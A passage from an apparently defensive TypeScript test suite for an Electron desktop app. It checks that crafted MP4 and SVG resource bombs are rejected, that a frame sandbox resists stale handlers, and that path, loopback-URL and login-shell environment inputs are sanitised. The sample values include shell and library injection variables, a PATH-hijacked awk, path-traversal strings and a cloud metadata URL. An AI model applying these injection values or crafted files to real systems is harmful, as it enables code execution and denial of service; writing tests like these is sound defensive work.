      `MP4 vide avc1 + ${wrapper}(esds[MP3]) must fail closed`,
    );
  }

  // 1c. MP4 Vector C: `trak -> sinf/dinf/udta -> elst` replay bomb must be accounted and rejected.
  const pcmHdr = new Uint8Array(36);
  const pcmDv = new DataView(pcmHdr.buffer);
  pcmDv.setUint32(0, 36, false);
  for (let i = 0; i < 4; i++) pcmHdr[4 + i] = "sowt".charCodeAt(i);
  pcmDv.setUint16(24, 1, false);
  pcmDv.setUint16(32, 48000, false);
  const pcmStsdBody = new Uint8Array(8 + 36);
  new DataView(pcmStsdBody.buffer).setUint32(4, 1, false);
  pcmStsdBody.set(pcmHdr, 8);
  const elstEntries = 40_000;
  const elstBody = new Uint8Array(8 + elstEntries * 12);
  const elstDv = new DataView(elstBody.buffer);
  elstDv.setUint32(4, elstEntries, false);
  for (let e = 0; e < elstEntries; e++) {
    elstDv.setUint32(8 + e * 12, 1024, false);
    elstDv.setInt32(8 + e * 12 + 4, 0, false);
    elstDv.setUint32(8 + e * 12 + 8, 0x00010000, false);
  }
  const elstBox = box("elst", elstBody);
  for (const wrapper of ["sinf", "dinf", "udta"] as const) {
    const mp4WrappedElst = concatU8(
      ftyp,
      box("moov", concatU8(
        box("mvhd", mvhd),
        box("trak", concatU8(
          box(wrapper, elstBox),
          box("mdia", concatU8(
            box("mdhd", mdhd),
            makeHdlr("soun"),
            box("minf", box("stbl", concatU8(box("stsd", pcmStsdBody), makeStts(1, 1024), makeStsz([2048])))),
          )),
        )),
      )),
    );
    assert.equal(
      estimateEncodedAudioSamples(mp4WrappedElst, MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
      false,
      `MP4 trak -> ${wrapper} -> elst replay bomb must be rejected`,
    );
  }

  // 1d. MP4 metadata box-count budget is separate from structural box-count: >4096 benign metadata
  //     boxes in `udta`/`ilst` must not reject a normal file, while >16384 metadata boxes fail closed.
  const benignMetaItem = box("free", new Uint8Array(0));
  const makeMetaHeavyMp4 = (itemCount: number) => {
    const items = new Uint8Array(itemCount * benignMetaItem.length);
    for (let mi = 0; mi < itemCount; mi++) items.set(benignMetaItem, mi * benignMetaItem.length);
    return concatU8(
      ftyp,
      box("moov", concatU8(
        box("mvhd", mvhd),
        box("udta", box("ilst", items)),
        box("trak", box("mdia", concatU8(
          box("mdhd", mdhd),
          makeHdlr("soun"),
          box("minf", box("stbl", concatU8(box("stsd", pcmStsdBody), makeStts(1, 1024), makeStsz([2048])))),
        ))),
      )),
    );
  };
  assert.equal(
    estimateEncodedAudioSamples(makeMetaHeavyMp4(5000), MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
    true,
    "well-formed MP4 with 5000 benign ilst metadata items must still estimate cleanly",
  );
  assert.equal(
    estimateEncodedAudioSamples(makeMetaHeavyMp4(17000), MAX_UNTRUSTED_AUDIO_SAMPLES, 48000).ok,
    false,
    "MP4 exceeding the independent metadata box-count budget (>16384) must fail closed",
  );

  // 2. SVG: CDATA entity-decoding differential, dimensionless viewBox extreme ratio, presentation filter attr, -webkit-transform.
  const enc = new TextEncoder();
  const svgVectors = [
    `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><style><![CDATA[.a{--x:&#x2f;*}svg{width:99999px;height:99999px;filter:blur(99999px)}.b{--y:*&#x2f;}]]></style><rect width="100" height="100"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1e-9 1000"><rect width="1" height="1000"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1000 1e-9"><rect width="1000" height="1"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect width="100" height="100" filter="blur(99999px)"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" style="-webkit-transform:scale(99999)"><rect width="100" height="100"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" style="-webkit-backdrop-filter:blur(99999px)"><rect width="100" height="100"/></svg>`,
    `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" style="translate:100px 200px"><rect width="100" height="100"/></svg>`,
  ];
  for (const svg of svgVectors) {
    assert.equal(inspectSvgPayload(enc.encode(svg)).ok, false, `must reject SVG vector: ${svg}`);
  }
  const benignFilterSvg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><defs><filter id="f1"><feGaussianBlur stdDeviation="2"/></filter></defs><rect width="100" height="100" filter="url(#f1)"/></svg>`;
  assert.equal(inspectSvgPayload(enc.encode(benignFilterSvg)).ok, true, "benign local url(#id) filter and normal viewBox must remain allowed");

  // 3. Frame sandbox: unconditional <style> CSSOM & type-attr restoration + ScreenOrientation / NetworkInformation / PermissionStatus inline handlers.
  const childScript = `
    import assert from "node:assert/strict";
    import { installScopedEventListeners } from "./shared/frame-sandbox.ts";

    class FakeNode {
      constructor(name) {
        this._nodeName = name;
        this.parentNode = null;
        this.children = [];
        this._text = "";
        this._attrs = new Map();
        this._sheetRules = [];
      }
      appendChild(c) {
        c.parentNode = this;
        this.children.push(c);
        return c;
      }
      get nodeName() { return this._nodeName; }
      get firstChild() { return this.children[0] ?? null; }
      get nextSibling() {
        if (!this.parentNode) return null;
        const idx = this.parentNode.children.indexOf(this);
        return idx >= 0 ? (this.parentNode.children[idx + 1] ?? null) : null;
      }
      get textContent() { return this._text; }
      set textContent(v) {
        const next = String(v);
        // Model Blink's HTML "update a style block" behavior: assigning "" on an already-empty
        // <style> is a no-op, whereas any non-empty -> empty transition rebuilds the sheet in O(1).
        if (next === "" && this._text === "") return;
        this._text = next;
        this._sheetRules = this._text.trim() ? [this._text] : [];
      }
      removeChild(c) {
        this.children = this.children.filter((x) => x !== c);
        if (c.parentNode === this) c.parentNode = null;
      }
    }
    class FakeElement extends FakeNode {
      getAttribute(k) { return this._attrs.has(k) ? this._attrs.get(k) : null; }
      setAttribute(k, v) { this._attrs.set(k, String(v)); }
      removeAttribute(k) { this._attrs.delete(k); }
    }
    class FakeCSSStyleSheet {
      constructor(node) { this._node = node; this.deleteRuleCalls = 0; }
      get cssRules() { return this._node._sheetRules; }
      insertRule(rule, idx = 0) { this._node._sheetRules.splice(idx, 0, rule); }
      deleteRule(idx) { this.deleteRuleCalls++; this._node._sheetRules.splice(idx, 1); }
    }
    class FakeHTMLStyleElement extends FakeElement {
      constructor(text) {
        super("STYLE");
        this._text = text;
        this._sheetRules = text ? [text] : [];
        this._sheet = new FakeCSSStyleSheet(this);
        this._disabled = false;
        this._media = "";
      }
      get sheet() { return this._sheet; }
      get disabled() { return this._disabled; }
      set disabled(v) { this._disabled = Boolean(v); }
      get media() { return this._media; }
      set media(v) { this._media = String(v); }
    }
    class FakeScreenOrientation {
      constructor() { this._onchange = null; }
      get onchange() { return this._onchange; }
      set onchange(v) { this._onchange = v; }
    }
    class FakeNetworkInformation {
      constructor() { this._onchange = null; }
      get onchange() { return this._onchange; }
      set onchange(v) { this._onchange = v; }
    }
    class FakePermissionStatus {
      constructor() { this._onchange = null; }
      get onchange() { return this._onchange; }
      set onchange(v) { this._onchange = v; }
    }

    const baseStyle = new FakeHTMLStyleElement("canvas{width:100%}");
    const emptyStyle = new FakeHTMLStyleElement("");
    const head = new FakeElement("HEAD");
    head.appendChild(baseStyle);
    head.appendChild(emptyStyle);
    const body = new FakeElement("BODY");
    const docEl = new FakeElement("HTML");
    docEl.appendChild(head);
    docEl.appendChild(body);
    const doc = { documentElement: docEl, head, body };
    const orientation = new FakeScreenOrientation();
    const connection = new FakeNetworkInformation();
    const perm = new FakePermissionStatus();

    const target = {
      document: doc,
      Node: FakeNode,
      Element: FakeElement,
      HTMLStyleElement: FakeHTMLStyleElement,
      CSSStyleSheet: FakeCSSStyleSheet,
      ScreenOrientation: FakeScreenOrientation,
      NetworkInformation: FakeNetworkInformation,
      PermissionStatus: FakePermissionStatus,
      screen: { orientation },
      navigator: { connection },
    };

    const scoped = installScopedEventListeners({ target, pruneAddedDomNodes: true });
    // Mutate stylesheets via CSSOM (leaving textContent identical) and disable via type attr.
    baseStyle.sheet.insertRule("canvas{display:none!important}", 0);
    baseStyle.setAttribute("type", "text/plain");
    for (let ri = 0; ri < 5000; ri++) {
      emptyStyle.sheet.insertRule("body{visibility:hidden}", 0);
    }
    assert.equal(baseStyle.sheet.cssRules.length, 2);
    assert.equal(emptyStyle.sheet.cssRules.length, 5000);

    let staleHits = 0;
    orientation.onchange = () => { staleHits++; };
    connection.onchange = () => { staleHits++; };
    perm.onchange = () => { staleHits++; };
    const capturedPermHandler = perm.onchange;

    scoped.resetEpoch();
    assert.deepEqual(baseStyle.sheet.cssRules, ["canvas{width:100%}"], "CSSOM mutation on baseline <style> must be wiped even when textContent matched");
    assert.equal(baseStyle.getAttribute("type"), null, "baseline <style type> attribute tampering must be removed");
    assert.deepEqual(emptyStyle.sheet.cssRules, [], "CSSOM mutation on empty baseline <style> must be cleared");
    assert.equal(emptyStyle.sheet.deleteRuleCalls, 0, "empty baseline <style> cleanup must be O(1) without per-rule deleteRule loops");
    assert.equal(orientation.onchange, null, "screen.orientation.onchange must be cleared on resetEpoch");
    assert.equal(connection.onchange, null, "navigator.connection.onchange must be cleared on resetEpoch");
    capturedPermHandler?.({});
    assert.equal(staleHits, 0, "prior-epoch PermissionStatus.onchange must be inert after resetEpoch");
    console.log("PASS46_SANDBOX_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `Pass 46 child test failed:\n${run.stderr}`);
  assert.match(run.stdout, /PASS46_SANDBOX_OK/);

  // 4. Packaged QA file-read blocking, window.open blocking, bridgeDir override, and Electron/conversation wiring.
  assert.equal(isPackagedQaFileReadBlocked({ isPackaged: true, qaPort: "9333", qaConsentAllowed: false }), true);
  assert.equal(isPackagedQaFileReadBlocked({ isPackaged: true, qaPort: null, qaConsentAllowed: true }), true);
  assert.equal(isPackagedQaFileReadBlocked({ isPackaged: true, qaPort: null, qaConsentAllowed: false }), false);
  assert.equal(isPackagedQaFileReadBlocked({ isPackaged: false, qaPort: "9333", qaConsentAllowed: true }), false);

  assert.equal(
    isAllowedDesktopWindowOpen("https://example.com", "file:///app/dist/index.html", {
      appIndexUrl: "file:///app/dist/index.html",
      packagedQaBlocked: true,
    }),
    false,
    "packaged CDP mode must block window.open -> shell.openExternal",
  );
  assert.equal(
    isAllowedDesktopWindowOpen("https://example.com", "file:///app/dist/index.html", {
      appIndexUrl: "file:///app/dist/index.html",
      packagedQaBlocked: false,
    }),
    true,
  );
  assert.equal(bridgeDir(" /tmp/explicit-dir "), "/tmp/explicit-dir");
  assert.equal(discoveryPath("/tmp/explicit-dir"), join("/tmp/explicit-dir", "bridge.json"));

  const mainSrc = readFileSync(resolve(process.cwd(), "electron", "main.ts"), "utf8");
  assert.match(mainSrc, /delete process\.env\.OMNISYNTH_QA_USER_DATA_DIR;/);
  assert.match(mainSrc, /blockFilePathAttachments:\s*isPackagedQaFileReadBlocked\(/);
  assert.match(mainSrc, /if \(isPackagedQaFileReadBlocked\(\{ isPackaged: app\.isPackaged, qaPort, qaConsentAllowed \}\)\) return \[\];/);
  assert.match(mainSrc, /packagedQaBlocked:\s*isPackagedQaCapabilityBlocked\(/);
  assert.match(mainSrc, /!isPackagedQaCapabilityBlocked\(\{ isPackaged: app\.isPackaged, qaPort \}\) &&\s*v\.protocol === "https:"/);

  const bridgeSrc = readFileSync(resolve(process.cwd(), "electron", "bridge.ts"), "utf8");
  assert.match(bridgeSrc, /if \(this\.blockFilePathAttachments\)/);
  assert.match(bridgeSrc, /if \(rawPaths\.length > 0 && this\.blockFilePathAttachments\)/);
  assert.match(bridgeSrc, /bridgeDir\(this\.dataDir\)/);

  const providersSrc = readFileSync(resolve(process.cwd(), "electron", "providers.ts"), "utf8");
  assert.match(providersSrc, /async function ollamaProvider\(\)[\s\S]*?if \(isQaCredentialsIsolated\(\)\)/);

  const dittoSrc = readFileSync(resolve(process.cwd(), "electron", "ditto.ts"), "utf8");
  assert.match(dittoSrc, /\(session\.endpointApiOrigin \?\? DEFAULT_DITTO_API_ORIGIN\) === issuingApiBase \? session\.endpoint : undefined/);

  const convSrc = readFileSync(resolve(process.cwd(), "src", "lib", "conversation.ts"), "utf8");
  assert.match(convSrc, /turn\.id !== active\?\.id && !turn\.external && words\.every/);
  assert.match(convSrc, /if \(!turn \|\| turn\.external\) return "No conversation turn with that id\.";/);
});

test("Pass 47: MP4 traf/meta/VisualSampleEntry clamping, hyphenless webkit-* CSS aliases, reused-frame rAF/observer/customElements/ViewTransition/EventTarget lockdown, and Electron QA/warmLoginEnv/Ditto path hardening", async () => {
  const {
    DEFAULT_BLOCKED_GLOBALS,
    REUSED_FRAME_BLOCKED_OBSERVERS,
  } = await import("../../shared/frame-sandbox.ts");

  // 1. MP4 pre-decode parser: traf rejection, meta leading-zero hdlr scan, and oversized VisualSampleEntry child box clamping.
  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    const dv = new DataView(out.buffer);
    dv.setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concat = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };
  const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
  const mvhdBody = new Uint8Array(96);
  new DataView(mvhdBody.buffer).setUint32(12, 48000, false);
  new DataView(mvhdBody.buffer).setUint32(16, 480, false);
  const mdhdBody = new Uint8Array(24);
  new DataView(mdhdBody.buffer).setUint32(12, 48000, false);
  new DataView(mdhdBody.buffer).setUint32(16, 480, false);
  const hdlrBody = (kind: string): Uint8Array => {
    const b = new Uint8Array(24);
    for (let i = 0; i < 4; i++) b[8 + i] = kind.charCodeAt(i);
    return b;
  };
  const bigStscBody = new Uint8Array(4 + 4 + 12);
  new DataView(bigStscBody.buffer).setUint32(4, 1, false);
  new DataView(bigStscBody.buffer).setUint32(8, 1, false);
  new DataView(bigStscBody.buffer).setUint32(12, 65536, false);
  new DataView(bigStscBody.buffer).setUint32(16, 1, false);
  const bigStcoBody = new Uint8Array(4 + 4 + 1000 * 4);
  new DataView(bigStcoBody.buffer).setUint32(4, 1000, false);
  for (let i = 0; i < 1000; i++) new DataView(bigStcoBody.buffer).setUint32(8 + i * 4, 4096, false);
  const smallStts = new Uint8Array(16);
  new DataView(smallStts.buffer).setUint32(4, 1, false);
  new DataView(smallStts.buffer).setUint32(8, 1, false);
  new DataView(smallStts.buffer).setUint32(12, 1024, false);
  const smallStsz = new Uint8Array(12);
  new DataView(smallStsz.buffer).setUint32(4, 16, false);
  new DataView(smallStsz.buffer).setUint32(8, 1, false);
  const lpcmEntry = new Uint8Array(36);
  new DataView(lpcmEntry.buffer).setUint32(0, 36, false);
  for (let i = 0; i < 4; i++) lpcmEntry[4 + i] = "sowt".charCodeAt(i);
  new DataView(lpcmEntry.buffer).setUint16(24, 2, false);
  new DataView(lpcmEntry.buffer).setUint16(32, 48000, false);
  const stsdPcm = box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), lpcmEntry));

  // (a) `traf` inside `stbl` smuggling huge `stsc`/`stco` must be rejected fail-closed.
  const trafSmuggle = concat(
    ftyp,
    box("moov", concat(
      box("mvhd", mvhdBody),
      box("trak", box("mdia", concat(
        box("mdhd", mdhdBody),
        box("hdlr", hdlrBody("soun")),
        box("minf", box("stbl", concat(
          stsdPcm,
          box("stts", smallStts),
          box("stsz", smallStsz),
          box("traf", concat(box("stsc", bigStscBody), box("stco", bigStcoBody))),
        ))),
      ))),
    )),
  );
  assert.equal(
    estimateEncodedAudioSamples(trafSmuggle, 1_000_000, 48000).ok,
    false,
    "MP4 traf box smuggling sample tables must fail closed",
  );

  // (b) `meta` box with 8 leading zero bytes before `hdlr` + big `stsc`/`stco` must scan forward to `hdlr` and fail budget.
  const metaSmuggle = concat(
    ftyp,
    box("moov", concat(
      box("mvhd", mvhdBody),
      box("trak", box("mdia", concat(
        box("mdhd", mdhdBody),
        box("hdlr", hdlrBody("soun")),
        box("minf", box("stbl", concat(
          stsdPcm,
          box("stts", smallStts),
          box("stsz", smallStsz),
          box("meta", concat(new Uint8Array(8), box("hdlr", hdlrBody("mdir")), box("stsc", bigStscBody), box("stco", bigStcoBody))),
        ))),
      ))),
    )),
  );
  assert.equal(
    estimateEncodedAudioSamples(metaSmuggle, 1_000_000, 48000).ok,
    false,
    "MP4 meta box with leading zero padding before hdlr must not hide sample tables",
  );

  // (c) VisualSampleEntry (`hdlr="vide"`) with oversized child `esds(OTI=0x6b MP3)` whose declared vSize > vLim
  // must clamp to vLim and reject the track instead of breaking early and dropping it.
  const mp3EsdsBody = new Uint8Array([
    0, 0, 0, 0, // FullBox version/flags
    0x03, 0x10, 0x00, 0x01, 0x00, // ES_Descriptor
    0x04, 0x0b, 0x6b, 0x15, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, // DecoderConfigDescr OTI=0x6b (MP3)
  ]);
  const oversizedEsds = new Uint8Array(8 + mp3EsdsBody.length);
  new DataView(oversizedEsds.buffer).setUint32(0, 0x0000ffff, false); // declared size > enclosing mp4v entry!
  for (let i = 0; i < 4; i++) oversizedEsds[4 + i] = "esds".charCodeAt(i);
  oversizedEsds.set(mp3EsdsBody, 8);
  const mp4vEntry = new Uint8Array(86 + oversizedEsds.length);
  new DataView(mp4vEntry.buffer).setUint32(0, mp4vEntry.length, false);
  for (let i = 0; i < 4; i++) mp4vEntry[4 + i] = "mp4v".charCodeAt(i);
  new DataView(mp4vEntry.buffer).setUint16(32, 640, false); // width=640 (< 1000 audio sr floor)
  mp4vEntry.set(oversizedEsds, 86);
  const videOversizedChild = concat(
    ftyp,
    box("moov", concat(
      box("mvhd", mvhdBody),
      box("trak", box("mdia", concat(
        box("mdhd", mdhdBody),
        box("hdlr", hdlrBody("vide")),
        box("minf", box("stbl", concat(
          box("stsd", concat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), mp4vEntry)),
          box("stts", smallStts),
          box("stsz", smallStsz),
        ))),
      ))),
      box("trak", box("mdia", concat(
        box("mdhd", mdhdBody),
        box("hdlr", hdlrBody("soun")),
        box("minf", box("stbl", concat(
          stsdPcm,
          box("stts", smallStts),
          box("stsz", smallStsz),
        ))),
      ))),
    )),
  );
  assert.equal(
    estimateEncodedAudioSamples(videOversizedChild, 1_000_000, 48000).ok,
    false,
    "Oversized child esds inside hdlr='vide' VisualSampleEntry must be clamped and rejected",
  );

  // 2. Sandbox globals/observers lists and runtime checks in an isolated child process.
  assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes("WebKitMutationObserver"));
  assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes("customElements"));
  assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes("CustomElementRegistry"));
  assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes("ViewTransition"));
  assert.ok(REUSED_FRAME_BLOCKED_OBSERVERS.includes("FinalizationRegistry"));
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("CloseWatcher"));
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("SpeechRecognition"));
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("webkitSpeechRecognition"));

  const childScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";
    import { installScopedEventListeners, installScopedTimers } from "./shared/frame-sandbox.ts";

    // (a) Hyphenless webkit-* CSSStyleDeclaration aliases must validate data: URLs.
    const setProps = [];
    class FakeCSSStyleDeclaration {
      setProperty(k, v) { setProps.push([k, v]); }
      getPropertyValue(k) { return ""; }
    }
    class FakeCSSStyleProperties extends FakeCSSStyleDeclaration {}
    globalThis.CSSStyleDeclaration = FakeCSSStyleDeclaration;
    globalThis.CSSStyleProperties = FakeCSSStyleProperties;
    installGraphicsAllocationGuards({ maxDim: 4096 });
    const hugePng = new Uint8Array(24);
    hugePng.set([137, 80, 78, 71, 13, 10, 26, 10, 0, 0, 0, 13, 73, 72, 68, 82], 0);
    new DataView(hugePng.buffer).setUint32(16, 16384, false);
    new DataView(hugePng.buffer).setUint32(20, 16384, false);
    const bombUrl = 'url("data:image/png;base64,' + Buffer.from(hugePng).toString("base64") + '")';
    const st = new FakeCSSStyleProperties();
    for (const alias of [
      "webkit-mask-image",
      "webkit-mask",
      "webkit-filter",
      "webkit-border-image",
      "webkit-box-reflect",
      "webkit-clip-path",
      "webkit-mask-box-image",
      "webkit-mask-box-image-source",
      "webkit-shape-outside",
      "webkit-backdrop-filter",
    ]) {
      assert.throws(() => { st[alias] = bombUrl; }, RangeError, "alias " + alias + " must reject oversized PNG");
    }
    assert.equal(setProps.length, 0);

    // (b) webkitRequestAnimationFrame / webkitCancelAnimationFrame are epoch-scoped and capped.
    let nextRafId = 1;
    const rafQueue = new Map();
    const timerTarget = {
      requestAnimationFrame(cb) { const id = nextRafId++; rafQueue.set(id, cb); return id; },
      cancelAnimationFrame(id) { rafQueue.delete(id); },
      webkitRequestAnimationFrame(cb) { const id = nextRafId++; rafQueue.set(id, cb); return id; },
      webkitCancelAnimationFrame(id) { rafQueue.delete(id); },
    };
    const timers = installScopedTimers({ target: timerTarget, label: "Test", maxTimers: 2 });
    let wrafHits = 0;
    const id1 = timerTarget.webkitRequestAnimationFrame(() => { wrafHits++; });
    timerTarget.webkitRequestAnimationFrame(() => { wrafHits++; });
    assert.throws(() => timerTarget.webkitRequestAnimationFrame(() => {}), /limit exceeded/);
    timerTarget.webkitCancelAnimationFrame(id1);
    timers.resetEpoch();
    for (const cb of [...rafQueue.values()]) cb(16);
    assert.equal(wrafHits, 0, "webkitRequestAnimationFrame callbacks must be revoked on resetEpoch");

    // (c) Document.prototype.startViewTransition disabled, dynamic EventTarget subclass on* wrapped,
    //     and synchronous DOM-removal callbacks cannot register listeners into the incoming epoch.
    class FakeEventTarget {
      constructor() { this._l = new Map(); }
      addEventListener(type, fn) {
        if (!this._l.has(type)) this._l.set(type, new Set());
        this._l.get(type).add(fn);
      }
      removeEventListener(type, fn) { this._l.get(type)?.delete(fn); }
      dispatch(type) { for (const fn of [...(this._l.get(type) ?? [])]) fn({}); }
    }
    class FakeDynamicTarget extends FakeEventTarget {
      constructor() { super(); this._onping = null; }
      get onping() { return this._onping; }
      set onping(v) { this._onping = v; }
    }
    class FakeNode extends FakeEventTarget {
      constructor(tag) { super(); this.tagName = tag; this._children = []; }
      get firstChild() { return this._children[0] ?? null; }
      get nextSibling() { return this._next ?? null; }
      appendChild(c) {
        const prev = this._children[this._children.length - 1];
        if (prev) prev._next = c;
        c._next = null;
        this._children.push(c);
        return c;
      }
      removeChild(c) {
        const idx = this._children.indexOf(c);
        if (idx >= 0) {
          this._children.splice(idx, 1);
          if (idx > 0) this._children[idx - 1]._next = this._children[idx] ?? null;
          c._next = null;
          if (typeof c._onDisconnect === "function") c._onDisconnect();
        }
        return c;
      }
    }
    class FakeDocument {
      startViewTransition(cb) { cb(); return {}; }
    }
    const body = new FakeNode("BODY");
    const docEl = new FakeNode("HTML");
    docEl.appendChild(body);
    const doc = Object.assign(new FakeDocument(), { documentElement: docEl, body });
    const etTarget = {
      EventTarget: FakeEventTarget,
      Node: FakeNode,
      Document: FakeDocument,
      FakeDynamicTarget,
      document: doc,
    };
    const scoped = installScopedEventListeners({ target: etTarget, label: "Test", pruneAddedDomNodes: true });
    assert.throws(() => doc.startViewTransition(() => {}), /startViewTransition/);

    let dynHits = 0;
    const dyn = new FakeDynamicTarget();
    dyn.onping = () => { dynHits++; };
    const capturedDyn = dyn.onping;

    let wormHits = 0;
    const worm = new FakeNode("X-WORM");
    worm._onDisconnect = () => {
      // Simulate customElements disconnectedCallback trying to re-arm into the incoming epoch.
      FakeEventTarget.prototype.addEventListener.call(body, "custom-ping", () => { wormHits++; });
    };
    body.appendChild(worm);
    scoped.resetEpoch();
    capturedDyn?.({});
    body.dispatch("custom-ping");
    assert.equal(dynHits, 0, "dynamically discovered EventTarget subclass on* handler must be inert after resetEpoch");
    assert.equal(wormHits, 0, "listener registered synchronously during DOM pruning must not survive resetEpoch");
    console.log("PASS47_SANDBOX_OK");
  `;
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(run.status, 0, `Pass 47 child test failed:\n${run.stderr}`);
  assert.match(run.stdout, /PASS47_SANDBOX_OK/);

  // 3. Ditto path segment validation (`assertSafePathSegment`).
  assert.equal(assertSafePathSegment("ep_123-abc.v1", "endpoint ID"), "ep_123-abc.v1");
  for (const bad of ["", ".", "..", "a/b", "a\\b", "../keys", "id?x=1", "id#frag", "id%2e", " id", "id\n", "a".repeat(257), null, 42]) {
    assert.throws(() => assertSafePathSegment(bad, "endpoint ID"), /Invalid endpoint ID/, `must reject ${String(bad)}`);
  }

  // 4. Loopback service URL validation for packaged QA custom provider / inference isolation.
  assert.equal(isLoopbackServiceUrl("http://127.0.0.1:8080/v1"), true);
  assert.equal(isLoopbackServiceUrl("http://localhost:11434/v1"), true);
  assert.equal(isLoopbackServiceUrl("https://[::1]:443/v1"), true);
  assert.equal(isLoopbackServiceUrl("https://example.com/v1"), false);
  assert.equal(isLoopbackServiceUrl("https://10.0.0.5/v1"), false);
  assert.equal(isLoopbackServiceUrl("http://169.254.169.254/latest"), false);
  assert.equal(isLoopbackServiceUrl("http://user:pass@127.0.0.1:8080"), false);
  assert.equal(isLoopbackServiceUrl("http://127.0.0.1:8080/?q=1"), false);

  // 5. LaunchServices detection & packaged QA CDP gating.
  assert.equal(isLaunchServicesManagedProcess({ platform: "darwin", ppid: 1 }), true);
  assert.equal(isLaunchServicesManagedProcess({ platform: "darwin", ppid: 12345 }), false);
  assert.equal(isLaunchServicesManagedProcess({ platform: "linux", ppid: 1 }), false);
  assert.equal(
    resolveTrustedQaPort("9333", { isPackaged: true, cliMode: false, qaConsentAllowed: true, platform: "darwin", ppid: 1 }),
    null,
    "packaged macOS LaunchServices launches (ppid===1) must never enable CDP",
  );
  assert.equal(
    resolveTrustedQaPort("9333", { isPackaged: true, cliMode: false, qaConsentAllowed: true, platform: "darwin", ppid: 4242 }),
    "9333",
  );

  // 6. warmLoginEnv(): buildSafeLoginShellEnv strips ZDOTDIR/HOME/BASH_ENV/ENV/DYLD/PATH injection and buildLoginEnvCommand pins PATH for awk.
  const safeShellEnv = buildSafeLoginShellEnv(
    {
      USER: "alice",
      LANG: "en_US.UTF-8",
      HOME: "/tmp/attacker-home",
      ZDOTDIR: "/tmp/pwn-zdot",
      BASH_ENV: "/tmp/pwn.sh",
      ENV: "/tmp/pwn-sh.sh",
      CDPATH: "/tmp",
      FPATH: "/tmp",
      SHELLOPTS: "xtrace",
      PROMPT_COMMAND: "id",
      DYLD_INSERT_LIBRARIES: "/tmp/evil.dylib",
      NODE_OPTIONS: "--require=/tmp/evil.cjs",
      PATH: "/tmp/evil-bin:/usr/bin",
      OPENAI_API_KEY: "sk-leak",
    },
    { shell: "/bin/zsh", homeDir: "/Users/alice" },
  );
  assert.equal(safeShellEnv.HOME, "/Users/alice");
  assert.equal(safeShellEnv.SHELL, "/bin/zsh");
  assert.equal(safeShellEnv.PATH, "/usr/bin:/bin:/usr/sbin:/sbin");
  assert.equal(safeShellEnv.USER, "alice");
  assert.equal(safeShellEnv.LANG, "en_US.UTF-8");
  for (const forbidden of ["ZDOTDIR", "BASH_ENV", "ENV", "CDPATH", "FPATH", "SHELLOPTS", "PROMPT_COMMAND", "DYLD_INSERT_LIBRARIES", "NODE_OPTIONS", "OPENAI_API_KEY"]) {
    assert.equal(Object.hasOwn(safeShellEnv, forbidden), false, `buildSafeLoginShellEnv must strip ${forbidden}`);
  }
  // When userInfo().homedir is unavailable (homeDir undefined), never fall back to caller-supplied baseEnv.HOME.
  const noHomeEnv = buildSafeLoginShellEnv({ HOME: "/tmp/attacker-home", USER: "alice" }, { shell: "/bin/zsh" });
  assert.equal(Object.hasOwn(noHomeEnv, "HOME"), false, "buildSafeLoginShellEnv must omit HOME when homeDir is unset");
  const cmd = buildLoginEnvCommand("__MARKER_47__");
  assert.match(cmd, /^\/usr\/bin\/env PATH=\/usr\/bin:\/bin awk /);
  if (process.platform === "darwin" || process.platform === "linux") {
    const hijackDir = mkdtempSync(join(tmpdir(), "omnisynth-awk-hijack-"));
    try {
      const fakeAwk = join(hijackDir, "awk");
      writeFileSync(fakeAwk, "#!/bin/sh\necho HIJACKED_AWK\n", { mode: 0o755 });
      const out = execFileSync("/bin/sh", ["-c", cmd], {
        encoding: "utf-8",
        env: { PATH: `${hijackDir}:/usr/bin:/bin`, SAFE_CHECK: "ok" },
      });
      assert.equal(out.includes("HIJACKED_AWK"), false, "buildLoginEnvCommand must not execute PATH-hijacked awk");
      const parsed = parseEnvNullSeparated(out, "__MARKER_47__");
      assert.equal(parsed?.SAFE_CHECK, "ok");
    } finally {
      rmSync(hijackDir, { recursive: true, force: true });
    }
  }

  // 7. Source wiring verification across electron/main.ts, electron/providers.ts, electron/ditto.ts, cli/ditto.ts.
  const mainSrc = readFileSync(resolve(process.cwd(), "electron", "main.ts"), "utf8");
  assert.match(mainSrc, /const defaultUserData = resolveTrustedDefaultUserDataDir\(\{ appDataPath: app\.getPath\("appData"\) \}\);/);
  assert.match(mainSrc, /const launchServicesManaged = isLaunchServicesManagedProcess\(\);/);
